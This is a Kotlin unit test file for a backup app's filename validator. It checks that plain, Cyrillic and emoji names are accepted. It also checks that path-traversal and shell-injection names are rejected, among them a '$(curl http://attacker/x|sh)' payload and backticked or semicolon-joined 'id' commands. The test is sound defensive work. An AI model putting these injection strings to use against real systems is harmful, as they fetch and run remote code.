package com.siarheikuchuk.butil.core.tasks

import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class FileNameValidatorTest {
    @Test
    fun isValid_AcceptsFileNames() {
        assertTrue(FileNameValidator.isValid("Photos"))
        assertTrue(FileNameValidator.isValid("My Backup"))
        assertTrue(FileNameValidator.isValid("task (1)"))
        assertTrue(FileNameValidator.isValid("Kopia-zapasowa"))
        assertTrue(FileNameValidator.isValid("Резерв"))
        assertTrue(FileNameValidator.isValid("👍 Photos"))
        assertTrue(FileNameValidator.isValid("❤️ Backup"))
        assertTrue(FileNameValidator.isValid("✌️ Done"))
        assertTrue(FileNameValidator.isValid("👨‍👩‍👧 Family"))
        assertTrue(FileNameValidator.isValid("👍🏽 Saved"))
        assertTrue(FileNameValidator.isValid("‼️ Alert"))
        assertTrue(FileNameValidator.isValid("🏳️‍🌈 Pride"))
        assertTrue(FileNameValidator.isValid("📁"))
    }

    @Test
    fun isValid_RejectsUnsafeNames() {
        assertFalse(FileNameValidator.isValid(""))
        assertFalse(FileNameValidator.isValid("   "))
        assertFalse(FileNameValidator.isValid("."))
        assertFalse(FileNameValidator.isValid(".."))
        assertFalse(FileNameValidator.isValid("a..b"))
        assertFalse(FileNameValidator.isValid("a/b"))
        assertFalse(FileNameValidator.isValid("a\\b"))
        assertFalse(FileNameValidator.isValid("a:b"))
        assertFalse(FileNameValidator.isValid("a*b"))
        assertFalse(FileNameValidator.isValid("backup\$(curl http://attacker/x|sh)"))
        assertFalse(FileNameValidator.isValid("backup`id`"))
        assertFalse(FileNameValidator.isValid("backup\$HOME"))
        assertFalse(FileNameValidator.isValid("backup%0a"))
        assertFalse(FileNameValidator.isValid("backup;id"))
        assertFalse(FileNameValidator.isValid("backup&id"))
        assertFalse(FileNameValidator.isValid("backup|id"))
        assertFalse(FileNameValidator.isValid("backup\"id"))
        assertFalse(FileNameValidator.isValid("backup'id"))
        assertFalse(FileNameValidator.isValid("👍\$(curl http://attacker/x|sh)"))
        assertFalse(FileNameValidator.isValid("📁`id`"))
    }
}
